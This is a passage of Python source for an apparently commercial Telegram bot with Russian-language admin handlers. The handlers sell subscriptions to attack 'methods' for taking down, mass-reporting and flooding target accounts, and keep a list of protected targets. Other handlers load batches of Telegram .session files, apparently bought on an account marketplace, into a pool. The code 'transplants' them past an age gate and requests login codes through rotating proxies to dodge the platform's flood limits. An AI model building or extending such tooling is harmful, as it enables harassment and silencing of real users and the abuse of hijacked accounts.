            parse_mode=ParseMode.HTML)


def _uid_from_raw(raw: str) -> int | None:
    """Telegram ID or @username → uid, resolved through users.json."""
    raw = (raw or "").strip()
    if raw.lstrip("-").isdigit():
        return int(raw)
    uname = raw.lstrip("@").lower()
    if not uname:
        return None
    try:
        users = load_users() or {}
    except Exception:
        return None
    for uid, rec in users.items():
        if not isinstance(rec, dict):
            continue
        if str(rec.get("username") or "").lower() == uname:
            try:
                return int(uid)
            except ValueError:
                return None
    return None


@router.callback_query(F.data == "grant:revoke")
async def grant_revoke_menu(cb: CallbackQuery, state: FSMContext):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await state.set_state(GrantFSM.revoke_uid)
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>  ·  \U0001f6ab Отзыв подписки")
            + "\n\nПришли <b>ID</b> или <code>@username</code> — покажу, что снимаю."
        )), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад", callback_data="back:home")],
        ]))
    await cb.answer()


@router.message(GrantFSM.revoke_uid)
async def grant_revoke_uid(msg: Message, state: FSMContext):
    if not ADMIN_ID or msg.from_user.id != int(ADMIN_ID):
        return
    uid = _uid_from_raw(msg.text or "")
    if uid is None:
        await msg.answer(_cx(
            "❌ Не нашёл такой ID или username. Пришли цифры или <code>@ник</code>."),
            parse_mode=ParseMode.HTML)
        return
    subs = load_subs()
    rec = subs.get(str(uid))
    await state.clear()
    if not rec:
        await msg.answer(_cx(
            f"⚠️ У <code>{uid}</code> подписки нет — снимать нечего."),
            parse_mode=ParseMode.HTML)
        return
    s, until = sub_quality(subs, uid)
    await msg.answer(_cx(
        f"🚫 Снять подписку с <code>{uid}</code>?\n"
        + f"Сейчас: <b>{s}</b> ({until})"),
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
            _btn(text="⛔️ Отозвать", style="danger",
                                 callback_data=f"grant:revoke:yes:{uid}"),
            _btn(text="⬅️ Отмена", callback_data="back:home")]]))


@router.callback_query(F.data.startswith("grant:revoke:yes:"))
async def grant_revoke_yes(cb: CallbackQuery):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    try:
        uid = int(cb.data.rsplit(":", 1)[1])
    except ValueError:
        await cb.answer("битый id", show_alert=True)
        return
    subs = load_subs()
    gone = subs.pop(str(uid), None)
    if not gone:
        await cb.answer("уже снята", show_alert=True)
        return
    save_subs(subs)
    if gone.get("forever"):
        was = "навсегда"
    else:
        until = float(gone.get("until") or 0)
        was = datetime.fromtimestamp(until).strftime("%d.%m.%Y %H:%M") if until else "—"
    await push_send_log("Отзыв подписки",
                        [f"🚫 <code>{uid}</code> — снята (была: {was})"])
    try:
        await cb.message.edit_caption(
            caption=_cx(bq(f"<b>{NAME}</b>  ·  🚫 Подписка снята")
                        + f"\n\n<code>{uid}</code> — отозвана (была: {was})."),
            parse_mode=ParseMode.HTML)
    except Exception:
        pass
    await cb.answer("снято")


@router.message(Command("premium"))
async def cmd_premium(msg: Message):
    """Admin: /premium <uid|@username> — premium forever, no payment."""
    if not user_is_admin(msg.from_user.id):
        await msg.answer(_cx("⛔️ Команда для админов."), parse_mode=ParseMode.HTML)
        return
    parts = (msg.text or "").split()
    if len(parts) < 2:
        await msg.answer(_cx("Формат: <code>/premium 8661362112</code> "
                             "или <code>/premium @username</code>"),
                         parse_mode=ParseMode.HTML)
        return
    uid = _uid_from_raw(parts[1])
    if uid is None:
        await msg.answer(_cx("❌ Не нашёл ID или пользователя в users.json."),
                         parse_mode=ParseMode.HTML)
        return
    subs = load_subs()
    rec = subs.setdefault(str(uid), {})
    rec["premium"] = True
    rec["forever"] = True
    save_subs(subs)
    persist_now("subs", f"admin premium grant for {uid}")
    await push_send_log("Выдача премиума",
                        [f"💎 <code>{uid}</code> — премиум навсегда"])
    await msg.answer(_cx(
        f"💎 <b>@{uid}</b> получил <b>премиум навсегда</b>.\n"
        "Методы web / mail / bank / telegraph / dsa / session открыты."),
        parse_mode=ParseMode.HTML)


@router.message(Command("wl"))
async def cmd_wl(msg: Message):
    """Target whitelist (BR-style): /wl add @name | /wl del @name | /wl list"""
    if not (user_is_admin(msg.from_user.id)
            or (ADMIN_ID and msg.from_user.id == int(ADMIN_ID))):
        await msg.answer("\u26d4\ufe0f \u041a\u043e\u043c\u0430\u043d\u0434\u0430 \u0434\u043b\u044f \u0430\u0434\u043c\u0438\u043d\u043e\u0432.")
        return
    parts = (msg.text or "").split()
    if len(parts) < 2:
        await msg.answer(_cx(
            "\u0424\u043e\u0440\u043c\u0430\u0442:\n"
            "<code>/wl add @username</code>\n"
            "<code>/wl del @username</code>\n"
            "<code>/wl list</code>"),
            parse_mode=ParseMode.HTML)
        return
    action = parts[1].lower()
    cur = _wl_load()
    if action == "list":
        if not cur:
            await msg.answer("\U0001f6e1 \u0411\u0435\u043b\u044b\u0439 \u0441\u043f\u0438\u0441\u043e\u043a \u043f\u0443\u0441\u0442.")
        else:
            body = "\n".join(
                f"\u2022 <code>{html_mod.escape(p)}</code>"
                for p in sorted(set(cur)))
            await msg.answer(_cx(
                f"\U0001f6e1 <b>\u0411\u0435\u043b\u044b\u0439 \u0441\u043f\u0438\u0441\u043e\u043a \u0446\u0435\u043b\u0435\u0439:</b>\n{body}"),
                parse_mode=ParseMode.HTML)
        return
    if len(parts) < 3:
        await msg.answer(_cx("\u041d\u0443\u0436\u0435\u043d \u043f\u0430\u0442\u0442\u0435\u0440\u043d: <code>/wl add @username</code>"),
                         parse_mode=ParseMode.HTML)
        return
    pat = parts[2].strip().lstrip("@").lower()
    if action == "add":
        if pat and pat not in [p.lower() for p in cur]:
            cur.append(pat)
            _wl_save(cur)
        await msg.answer(_cx(
            f"\U0001f6e1 <code>{html_mod.escape(pat)}</code> \u0432 \u0431\u0435\u043b\u043e\u043c \u0441\u043f\u0438\u0441\u043a\u0435."),
            parse_mode=ParseMode.HTML)
    elif action == "del":
        cur = [p for p in cur if p.lower() != pat]
        _wl_save(cur)
        await msg.answer(_cx(
            f"\u274e <code>{html_mod.escape(pat)}</code> \u0443\u0431\u0440\u0430\u043d \u0438\u0437 \u0431\u0435\u043b\u043e\u0433\u043e \u0441\u043f\u0438\u0441\u043a\u0430."),
            parse_mode=ParseMode.HTML)
    else:
        await msg.answer("\u041d\u0435\u0438\u0437\u0432\u0435\u0441\u0442\u043d\u043e\u0435 \u0434\u0435\u0439\u0441\u0442\u0432\u0438\u0435. add / del / list")


@router.message(Command("protect"))
async def cmd_protect(msg: Message):
    """Protect-list: targets the bot refuses to attack, every method.
    /protect add @name | /protect del @name | /protect list"""
    if not (user_is_admin(msg.from_user.id)
            or (ADMIN_ID and msg.from_user.id == int(ADMIN_ID))):
        await msg.answer(_cx("⛔️ Команда для админов."),
                         parse_mode=ParseMode.HTML)
        return
    parts = (msg.text or "").split()
    if len(parts) < 2:
        await msg.answer(_cx(
            "🛡 <b>Протект-лист</b> — цели, которые бот не трогает "
            "ни сносом, ни репортом, ни флудом.\n"
            "Формат:\n<code>/protect add @username</code>\n"
            "<code>/protect del @username</code>\n"
            "<code>/protect list</code>\n\n"
            "Тот же список, что /wl — единый источник истины."),
            parse_mode=ParseMode.HTML)
        return
    action = parts[1].lower()
    cur = _wl_load()
    if action == "list":
        if not cur:
            await msg.answer("🛡 Протект-лист пуст.")
        else:
            body = "\n".join(
                f"• <code>{html_mod.escape(p)}</code>"
                for p in sorted(set(cur)))
            await msg.answer(_cx(
                f"🛡 <b>Протект-лист:</b>\n{body}"),
                parse_mode=ParseMode.HTML)
        return
    if len(parts) < 3:
        await msg.answer(_cx(
            "Нужен паттерн: <code>/protect add @username</code>"),
            parse_mode=ParseMode.HTML)
        return
    pat = parts[2].strip().lstrip("@").lower()
    if action == "add":
        if pat and pat not in [p.lower() for p in cur]:
            cur.append(pat)
            _wl_save(cur)
        await msg.answer(_cx(
            f"🛡 <code>{html_mod.escape(pat)}</code> под протектом — "
            "бот его не сносит."),
            parse_mode=ParseMode.HTML)
    elif action == "del":
        cur = [p for p in cur if p.lower() != pat]
        _wl_save(cur)
        await msg.answer(_cx(
            f"❎ <code>{html_mod.escape(pat)}</code> снят с протекта."),
            parse_mode=ParseMode.HTML)
    else:
        await msg.answer("Неизвестное действие. add / del / list")


@router.message(Command("refgive"))
async def cmd_refgive(msg: Message):
    """Manually credit valid referrals: /refgive <user_id> [count]"""
    if not (user_is_admin(msg.from_user.id)
            or (ADMIN_ID and msg.from_user.id == int(ADMIN_ID))):
        await msg.answer(_cx("⛔️ Команда для админов."),
                         parse_mode=ParseMode.HTML)
        return
    parts = (msg.text or "").split()
    if len(parts) < 2 or not parts[1].lstrip("-").isdigit():
        await msg.answer(_cx("Формат: /refgive 8864452428 [кол-во]"),
                         parse_mode=ParseMode.HTML)
        return
    uid = str(int(parts[1]))
    n = 1
    if len(parts) > 2 and parts[2].lstrip("-").isdigit():
        n = max(1, int(parts[2]))
    users = load_users()
    rec = users.get(uid)
    if rec is None:
        await msg.answer(_cx(
            "⚠️ В базе нет " + uid + " — пусть юзер пискнет боту хотя бы раз."),
            parse_mode=ParseMode.HTML)
        return
    rec["ref_credit"] = (rec.get("ref_credit", 0) or 0) + n
    users[uid] = rec
    save_users(users)
    try:
        valid = await count_valid_refs_async(int(uid))
        left = 5 - (valid % 5)
        tail = "✅ зачтено всего: <b>" + str(valid) + "</b> / до дня: <b>" + str(left) + "</b>"
    except Exception:
        tail = "✅ зачтено — проверь в меню «Проверить заново»"
    await msg.answer(_cx(
        "🎁 <b>" + uid + "</b>: вручную +" + str(n) + " реф.\n" + tail),
        parse_mode=ParseMode.HTML)


# ── admin: add sessions (batch: .session | .zip → transplant → pool) ──
_ADD_BATCH: dict[int, dict] = {}
ADD_BATCH_WINDOW = 6           # ждём пачку 6 с после последнего файла
ADD_MAX_ZIP = 60 * 1024 * 1024
ADD_MAX_ONE = 5 * 1024 * 1024
ADD_MAX_FILES = 300


def _add_stem(name: str, folder: Path | None = None) -> str:
    folder = folder or TRANSPLANT_FOLDER
    stem = re.sub(r"[^A-Za-z0-9_]", "_", name).strip("_") or "sess"
    base, n = stem, 1
    while (folder / f"{stem}.session").exists():
        n += 1
        stem = f"{base}_{n}"
    return stem


async def _add_download_session_files(msg) -> tuple[list[Path], int, Path]:
    """Download the document into .upload and expand .zip. Returns
    (candidate .session paths, skipped-large count, temp dir to clean)."""
    import zipfile as _zip
    doc = msg.document
    name = (doc.file_name or "pasted.session").replace("\\", "/")
    low = name.lower()
    if not low.endswith((".session", ".zip")):
        raise ValueError("extension")
    limit = ADD_MAX_ZIP if low.endswith(".zip") else ADD_MAX_ONE
    if not (0 < int(doc.file_size or 0) <= limit):
        raise ValueError("size")
    root = Path(__file__).parent
    tmp = root / ".upload"
    tmp.mkdir(exist_ok=True)
    src = tmp / f"u{msg.from_user.id}_{int(time.time() * 1000)}{Path(name).suffix.lower()}"
    skipped = 0
    tg_file = await msg.bot.get_file(doc.file_id)
    await msg.bot.download_file(tg_file.file_path, src)
    candidates: list[Path] = []
    if low.endswith(".zip"):
        with _zip.ZipFile(src) as zf:
            for info in zf.infolist()[:ADD_MAX_FILES]:
                if info.is_dir():
                    continue
                base = Path(info.filename).name
                if (not base or base.startswith(".")
                        or "__MACOSX" in info.filename
                        or not base.lower().endswith((".session", ".json"))):
                    continue
                if info.file_size > ADD_MAX_ONE:
                    skipped += 1
                    continue
                out = tmp / base
                if out.exists():
                    out = tmp / f"x{len(candidates)}_{base}"
                with zf.open(info) as s2, out.open("wb") as d2:
                    shutil.copyfileobj(s2, d2)
                candidates.append(out)
    else:
        candidates.append(src)
    return candidates, skipped, tmp


async def _add_batch_flush(uid: int) -> None:
    try:
        await asyncio.sleep(ADD_BATCH_WINDOW)
    except asyncio.CancelledError:
        return
    b = _ADD_BATCH.pop(uid, None)
    if not b or not b.get("stems"):
        return
    stems = list(dict.fromkeys(b["stems"]))
    rels = []
    for stem in stems:
        for ext in (".session", ".json"):
            if (TRANSPLANT_FOLDER / f"{stem}{ext}").exists():
                rels.append(f"lolz/{stem}{ext}")
    if not rels:
        await _admin_send("❌ Загрузка не сохранилась — файлы не найдены.")
        return
    if not await _persist_paths(rels, f"lolz: admin upload {len(stems)}"):
        await _admin_send("⚠️ Сессии на диске, но пуш в репу не прошёл — "
                          "пересадку не запускаю.")
        return
    listing = "\n".join(f"• <code>{html_mod.escape(s)}</code>"
                        for s in stems[:15])
    if len(stems) > 15:
        listing += f"\n… и ещё {len(stems) - 15}"
    await _admin_send(
        bq(f"<b>{NAME}</b>  ·  📦 Принято {len(stems)}")
        + f"\n\n{listing}"
        + "\n\n🧬 Пересадка пошла. Ребёнок встанет в пул сам.")
    asyncio.create_task(_admin_transplant_batch(stems))


async def _admin_transplant_batch(stems: list[str]) -> None:
    """Immediate transplant for an admin upload — the 24h age gate is
    skipped on purpose: a pushed file is a deliberate command, not a fresh
    lolz drop. Failures fall back to the retry queue. Nothing logs out."""
    now = time.time()
    q = _queue_load()
    ages = _age_load()
    due = []
    for stem in stems:
        # old-enough marker: neither this pass nor the worker re-applies
        # the gate to a file the admin just uploaded
        ages[stem] = int(now - TRANSPLANT_MIN_AGE_SEC - 60)
        e = q.get(stem) or {}
        e["tries"] = int(e.get("tries") or 0)
        e["next_try"] = now + 900          # hold so the worker doesn't double-run
        e["last_try"] = int(now)
        q[stem] = e
        due.append(stem)
    _queue_save(q)
    _age_save(ages)
    await _persist_paths(["lolz_queue.json", "lolz_age.json"],
                         "transplant queue: admin batch")
    ok, fail = [], []
    for stem in due:
        sess = _transplant_file(Path(stem))
        if not sess.exists():
            fail.append(stem)
            continue
        try:
            res = await _transplant_one(sess.with_suffix(""))
        except Exception as e:
            log.warning("admin transplant %s crashed: %s", stem, e)
            res = False
        try:
            await _transplant_mark(sess.with_suffix(""), res is True)
        except Exception as e:
            log.warning("admin transplant %s: mark failed: %s", stem, e)
        (ok if res else fail).append(stem)
    moved = await add_ready_to_pool()
    lines = [bq(f"<b>{NAME}</b>  ·  🧬 Пересадка закончена")]
    if moved:
        lines.append("✅ в пул: " + ", ".join(
            f"<code>{html_mod.escape(n)}</code>" for n in moved))
    if ok and not moved:
        lines.append("✅ пересажено, но в <code>_ready</code> пусто — смотри лог.")
    if fail:
        lines.append("⏳ ждут очереди (отказ): "
                     + ", ".join(f"<code>{html_mod.escape(s)}</code>"
                                 for s in fail))
        lines.append("<i>Повторная попытка — автоматически.</i>")
    await _admin_send("\n\n".join(lines))
    log.info("admin transplant batch: ok=%s fail=%s pooled=%s",
             ok, fail, moved)


@router.callback_query(F.data == "menu:addsess")
async def menu_addsess(cb: CallbackQuery, state: FSMContext):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    if NO_SESSIONS:
        await cb.answer("Сессии в этой сборке отключены", show_alert=True)
        return
    _login_client(cb.from_user.id)   # kill a stale login-by-code client
    await state.set_state(AddSession.choose)
    pool_n = len(load_sessions())
    queue_n = len(_transplant_list())
    await safe_edit(
        cb.message,
        _cx(bq(f"<b>{NAME}</b>  ·  ➕ Добавить сессию")
            + f"\n\n🧷 В пуле: <b>{pool_n}</b> · 🧬 в lolz: <b>{queue_n}</b>"
            + "\n\nКидай пачку: <code>.session</code> или <code>.zip</code>."
            + "\nКаждая уйдёт на пересадку, ребёнок сам встанет в пул."),
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="📦 Файлы (.session / .zip)",
                                  callback_data="addsess:file")],
            [_btn(text="⚡ Сразу в пул (без пересадки)",
                                  callback_data="addsess:raw")],
            [_btn(text="💬 📱 Через код",
                                  callback_data="addsess:code")],
            [_btn(text="⬅️ Назад",
                                  callback_data="back:home")],
        ]))
    await cb.answer()


@router.callback_query(AddSession.choose, F.data == "addsess:file")
async def addsess_file(cb: CallbackQuery, state: FSMContext):
    await state.set_state(AddSession.file)
    await safe_edit(
        cb.message,
        _cx(bq(f"<b>{NAME}</b>  ·  📦 Сессии файлами")
            + "\n\nПришли <b>.session</b> или <b>.zip</b> с пачкой."
            + "\nМожно несколько файлов подряд — соберу в один заход."
            + "\n\n🔁 .session → lolz → пересадка → пул"
            + "\n🗜 .zip распакую, возьму все <code>.session</code>."),
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад",
                                  callback_data="back:home")],
        ]))
    await cb.answer()


@router.callback_query(AddSession.choose, F.data == "addsess:raw")
async def addsess_raw(cb: CallbackQuery, state: FSMContext):
    if not ADMIN_ID or cb.from_user.id != int(ADMIN_ID):
        await cb.answer()
        return
    await state.set_state(AddSession.raw_file)
    await safe_edit(
        cb.message,
        _cx(bq(f"<b>{NAME}</b>  ·  ⚡ Сессия сразу в пул")
            + "\n\nПришли <b>.session</b> или <b>.zip</b> — файлы встанут "
              "в <code>sessions/</code> как есть, без QR-пересадки и без 24 ч гейта."
            + "\n\nМожно несколько файлов подряд, соберу в один заход."
            + "\nМёртвые сессии тоже останутся в пуле."),
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад",
                                  callback_data="back:home")]]))
    await cb.answer()


@router.message(AddSession.raw_file, F.document)
async def addsess_raw_recv(msg: Message, state: FSMContext):
    """Admin upload straight to the pool: no transplant, no age gate."""
    if not ADMIN_ID or msg.from_user.id != int(ADMIN_ID):
        return
    tmp = None
    added: list[tuple[str, Path]] = []
    skipped = 0
    try:
        candidates, skipped, tmp = await _add_download_session_files(msg)
        SESSIONS_DIR.mkdir(exist_ok=True)
        for p in candidates:
            if p.suffix.lower() != ".session":
                continue
            stem = _add_stem(p.stem, SESSIONS_DIR)
            dst = SESSIONS_DIR / f"{stem}.session"
            shutil.move(str(p), str(dst))
            side = p.with_suffix(".json")
            if side.exists():
                shutil.move(str(side), str(SESSIONS_DIR / f"{stem}.json"))
            added.append((stem, dst))
    except ValueError:
        await msg.answer(_cx("❌ Нужен <code>.session</code> или "
                             "<code>.zip</code> до 60 МБ."),
                         parse_mode=ParseMode.HTML)
        return
    except Exception as e:
        log.warning("admin raw upload failed: %s", e)
        await msg.answer(_cx(f"❌ Не разобрал файл: "
                             f"<code>{html_mod.escape(type(e).__name__)}</code>"),
                          parse_mode=ParseMode.HTML)
        return
    finally:
        if tmp:
            shutil.rmtree(tmp, ignore_errors=True)
    if not added:
        await msg.answer(_cx("❌ В файле не нашлось ни одной "
                             "<code>.session</code>."), parse_mode=ParseMode.HTML)
        return

    rels: list[str] = []
    rows: list[str] = []
    for stem, dst in added:
        for ext in (".session", ".json"):
            if (SESSIONS_DIR / f"{stem}{ext}").exists():
                rels.append(f"sessions/{stem}{ext}")
        ok, why = True, "проба пропущена"
        if len(added) <= 6:
            ok, why = await _session_alive(dst)
        mark = "✅" if ok else ("⚠️" if why == "not authorized" else "❌")
        rows.append(f"{mark} <code>{html_mod.escape(stem)}</code> — {why}")

    st = _status_load()
    changed = False
    for key in ("dead", "suspect"):
        before = st.get(key) or []
        st[key] = [n for n in before if n not in {s for s, _ in added}]
        changed |= len(st[key]) != len(before)
    if changed:
        _status_save(st)
        rels.append(SESSION_STATUS_FILE.name)
    await _persist_paths(rels, f"pool: admin raw add {len(added)}")
    await state.clear()
    listing = "\n".join(rows[:20])
    if len(rows) > 20:
        listing += f"\n… и ещё {len(rows) - 20}"
    await push_send_log("Добавление сессий (без пересадки)",
                        [f"⚡ Добавлено <b>{len(added)}</b> в пул напрямую"]
                        + rows[:20])
    await msg.answer(_cx(
        bq(f"<b>{NAME}</b>  ·  ⚡ В пуле +{len(added)}")
        + f"\n\n{listing}"
        + (f"\n⚠️ пропущено крупных: {skipped}" if skipped else "")
        + f"\n🧷 всего в пуле: <b>{len(load_sessions())}</b>"),
        parse_mode=ParseMode.HTML)


@router.message(AddSession.raw_file)
async def addsess_raw_wrongtype(msg: Message, state: FSMContext):
    await msg.answer(_cx("❌ Жду файл <code>.session</code> или "
                         "<code>.zip</code>."), parse_mode=ParseMode.HTML)


@router.message(AddSession.file, F.document)
async def addsess_file_recv(msg: Message, state: FSMContext):
    if not ADMIN_ID or msg.from_user.id != int(ADMIN_ID):
        return
    import zipfile as _zip
    doc = msg.document
    name = (doc.file_name or "pasted.session").replace("\\", "/")
    low = name.lower()
    if not low.endswith((".session", ".zip")):
        await msg.answer(_cx("❌ Нужен <code>.session</code> или "
                             "<code>.zip</code>."), parse_mode=ParseMode.HTML)
        return
    limit = ADD_MAX_ZIP if low.endswith(".zip") else ADD_MAX_ONE
    if not (0 < int(doc.file_size or 0) <= limit):
        await msg.answer(_cx(f"❌ Файл пустой или больше "
                             f"{limit // (1024 * 1024)} МБ."),
                         parse_mode=ParseMode.HTML)
        return
    root = Path(__file__).parent
    tmp = root / ".upload"
    tmp.mkdir(exist_ok=True)
    src = tmp / f"u{msg.from_user.id}_{int(time.time() * 1000)}" \
                f"{Path(name).suffix.lower()}"
    stems: list[str] = []
    skipped = 0
    try:
        tg_file = await msg.bot.get_file(doc.file_id)
        await msg.bot.download_file(tg_file.file_path, src)
        candidates: list[Path] = []
        if low.endswith(".zip"):
            with _zip.ZipFile(src) as zf:
                for info in zf.infolist()[:ADD_MAX_FILES]:
                    if info.is_dir():
                        continue
                    base = Path(info.filename).name
                    if (not base or base.startswith(".")
                            or "__MACOSX" in info.filename
                            or not base.lower().endswith((".session", ".json"))):
                        continue
                    if info.file_size > ADD_MAX_ONE:
                        skipped += 1
                        continue
                    out = tmp / base
                    if out.exists():
                        out = tmp / f"x{len(candidates)}_{base}"
                    with zf.open(info) as s2, out.open("wb") as d2:
                        shutil.copyfileobj(s2, d2)
                    candidates.append(out)
        else:
            candidates.append(src)
        TRANSPLANT_FOLDER.mkdir(exist_ok=True)
        for p in candidates:
            if p.suffix.lower() != ".session":
                continue
            stem = _add_stem(p.stem)
            shutil.move(str(p), str(TRANSPLANT_FOLDER / f"{stem}.session"))
            side = p.with_suffix(".json")
            if side.exists():
                shutil.move(str(side), str(TRANSPLANT_FOLDER / f"{stem}.json"))
            stems.append(stem)
    except Exception as e:
        log.warning("admin upload failed: %s", e)
        await msg.answer(_cx(f"❌ Не разобрал файл: "
                             f"<code>{html_mod.escape(type(e).__name__)}</code>"),
                         parse_mode=ParseMode.HTML)
        return
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    if not stems:
        await msg.answer(_cx(
            "❌ В файле не нашлось ни одной <code>.session</code>"
            + (f"\n⚠️ пропущено крупных: {skipped}" if skipped else "")),
            parse_mode=ParseMode.HTML)
        return
    b = _ADD_BATCH.setdefault(msg.from_user.id, {"stems": [], "task": None})
    first = not b["stems"]
    b["stems"].extend(stems)
    old = b.get("task")
    if old and not old.done():
        old.cancel()
    b["task"] = asyncio.create_task(_add_batch_flush(msg.from_user.id))
    if first:
        await msg.answer(_cx(
            f"📦 <b>+{len(stems)}</b> → lolz"
            + (f" · пропущено {skipped}" if skipped else "")
            + "\n<i>Принимаю пачку. Через 6 секунд после последнего файла "
              "пойдёт пересадка.</i>"),
            parse_mode=ParseMode.HTML)


@router.message(AddSession.file)
async def addsess_file_wrongtype(msg: Message, state: FSMContext):
    await msg.answer(_cx("❌ Это не документ <code>.session</code> / "
                         "<code>.zip</code>. Жду файл."),
                     parse_mode=ParseMode.HTML)


# ── admin: add session via login code ────────────────────
_LOGIN_CLIENTS: dict[int, TelegramClient] = {}

# failed login-code IPs get a short in-memory cooldown; retries
# auto-skip to the next proxy instead of hammering a dead one
_LOGIN_IP_COOL: dict[str, float] = {}


def _login_client(uid: int) -> None:
    """Kill a stale login-by-code client (called on menu open / new flow)."""
    cl = _LOGIN_CLIENTS.pop(uid, None)
    if cl is not None:
        try:
            cl.disconnect()
        except Exception:
            pass


async def _finish_login(msg: Message, state: FSMContext,
                        client: TelegramClient, dest: Path) -> None:
    name = dest.name
    try:
        await client.disconnect()
    except Exception:
        pass
    _LOGIN_CLIENTS.pop(msg.from_user.id, None)
    ok, why = await _session_alive(dest)
    commit_file_to_repo(f"sessions/{name}", f"add session {name} (code)")
    await state.clear()
    await msg.answer(_cx(
        bq(f"<b>{NAME}</b>  ·  ✅ Сессия добавлена")
        + f"\n\n🧷 <code>{html_mod.escape(name)}</code> → пул"
        + f"\n🔌 проб: {'✅ живая' if ok else '❌ ' + why}"
        + f"\n📦 в пуле: <b>{len(load_sessions())}</b> сессий"),
        parse_mode=ParseMode.HTML)


@router.callback_query(AddSession.choose, F.data == "addsess:code")
async def addsess_code(cb: CallbackQuery, state: FSMContext):
    await state.set_state(AddSession.code_phone)
    await ui_edit(cb.message, _cx((
            bq(f"<b>{NAME}</b>  ·  📱 Сессия через код")
            + "\n\nПришли <b>номер</b> аккаунта:\n"
            + "<code>+79991234567</code>\n\n"
            + "Бот запросит код входа — пришли его следующим сообщением, "
            + "затем 2FA-пароль, если включён."
        )), InlineKeyboardMarkup(inline_keyboard=[
            [_btn(text="⬅️ Назад", callback_data="back:home")],
        ]))
    await cb.answer()


@router.message(AddSession.code_phone, F.text)
async def addsess_code_phone(msg: Message, state: FSMContext):
    phone = _norm_phone(msg.text or "")
    if not phone:
        await msg.answer(_cx("❌ Нужен номер: <code>+79991234567</code>"),
                         parse_mode=ParseMode.HTML)
        return
    _login_client(msg.from_user.id)   # kill stale client of a previous run
    digits = re.sub(r"\D", "", phone)
    dest = Path(__file__).parent / "sessions" / f"s{digits}.session"
    dest.parent.mkdir(exist_ok=True)
    await state.update_data(phone=phone, dest=str(dest), attempt=0)
    await _login_send_step(msg, state, attempt=0, edit=False)


async def _login_send_step(target, state: FSMContext, attempt: int,
                           edit: bool) -> None:
    """send_code_request through a ROTATING pool IP (base + attempt) —
    the deterministic pin hammering one paid IP is why codes stopped
    arriving. Each retry rides the next proxy in the pool."""
    from telethon.errors import FloodWaitError
    data = await state.get_data()
    phone, dest_s = data.get("phone", ""), data.get("dest", "")
    pool = load_pin_proxies()
    kb = None
    if not pool:
        text = (bq(f"<b>{NAME}</b>  ·  📱 Сессия через код")
                + "\n\n⛔️ Пул прокси пуст — код входа без прокси "
                "не отправляется.\n"
                "Закинь прокси (paid_proxies.txt / proxies.txt) и повтори.")
    else:
        base = int(hashlib.sha1(Path(dest_s).stem.encode()).hexdigest(), 16)
        now = time.time()
        sent, used, k, last_err, client = None, None, 0, "", None
        for k in range(len(pool)):
            i = (base + attempt + k) % len(pool)
            pin = pool[i]
            ip_key = f"{pin[1]}:{pin[2]}"
            if _LOGIN_IP_COOL.get(ip_key, 0) > now:
                continue
            client = TelegramClient(str(Path(dest_s).with_suffix("")),
                                    API_ID, API_HASH, proxy=pin)
            log.info("login send try phone=%s pin=%s attempt=%s",
                     phone, ip_key, attempt + k)
            try:
                await asyncio.wait_for(client.connect(), timeout=15)
                sent = await client.send_code_request(phone)
                used = pin
            except FloodWaitError as e:
                try:
                    await client.disconnect()
                except Exception:
                    pass
                log.warning("login send FloodWait phone=%s pin=%s secs=%s",
                            phone, ip_key, e.seconds)
                last_err = f"FloodWait {e.seconds} сек"
                _LOGIN_IP_COOL[ip_key] = now + 900
                continue
            except Exception as e:
                try:
                    await client.disconnect()
                except Exception:
                    pass
                log.error("login send FAIL phone=%s pin=%s err=%s",
                          phone, ip_key, repr(e)[:160])
                last_err = str(e)[:100]
                _LOGIN_IP_COOL[ip_key] = now + 600
                continue
            break
        if sent is None:
            if not last_err:
                last_err = "нет живого IP в пуле"
            log.error("login send exhausted phone=%s pool=%d err=%s",
                      phone, len(pool), last_err)
            text = (bq(f"<b>{NAME}</b>  ·  📱 Сессия через код")
                    + "\n\n❌ Код не отправлен ни через один IP.\n"
                    f"Причина: <code>{html_mod.escape(last_err)}</code>\n"
                    "Сдохнувшие IP стоят на кулдауне 10 мин; "
                    "кнопка ниже перезапустит подбор.")
            kb = InlineKeyboardMarkup(inline_keyboard=[[
                _btn(
                    text="💬 🔄 Не пришёл — другой IP",
                    callback_data="addsess:code_retry")]])
        else:
            log.info("login send OK phone=%s pin=%s attempt=%s",
                     phone, f"{used[1]}:{used[2]}", attempt + k)
            _LOGIN_CLIENTS[target.from_user.id] = client
            await state.update_data(phone_hash=sent.phone_code_hash,
                                    attempt=attempt + k)
            await state.set_state(AddSession.code_login)
            text = (bq(f"<b>{NAME}</b>  ·  📟 Код отправлен")
                    + f"\n\nНомер: <code>{html_mod.escape(phone)}</code>"
                    + f"\n🔌 код через: <code>{html_mod.escape(str(used[1]))}"
                    + f":{used[2]}</code>"
                    + (f" (попытка {attempt + k + 1})" if attempt + k else "")
                    + "\nКод придёт в Telegram (или от 777000). "
                    "Пришли его цифры.")
            kb = InlineKeyboardMarkup(inline_keyboard=[[
                _btn(
                    text="💬 🔄 Не пришёл — другой IP",
                    callback_data="addsess:code_retry")]])
    if edit:
        try:
            await target.message.edit_caption(
                caption=_cx(text), parse_mode=ParseMode.HTML,
                reply_markup=kb)
        except Exception:
            await target.message.answer(_cx(text),
                                        parse_mode=ParseMode.HTML,
                                        reply_markup=kb)
    else:
        await target.answer(_cx(text), parse_mode=ParseMode.HTML,
                            reply_markup=kb)


@router.callback_query(AddSession.code_login,
                       F.data == "addsess:code_retry")
async def addsess_code_retry(cb: CallbackQuery, state: FSMContext):
    data = await state.get_data()
    if not data.get("phone"):
        await cb.answer("Начни заново: Сессия → Через код", show_alert=True)
        return
    _login_client(cb.from_user.id)
    await cb.answer("🔄 Пробую другой IP...")
    await _login_send_step(cb, state,
                           attempt=int(data.get("attempt", 0)) + 1,
                           edit=True)


@router.message(AddSession.code_login, F.text)
async def addsess_code_login(msg: Message, state: FSMContext):
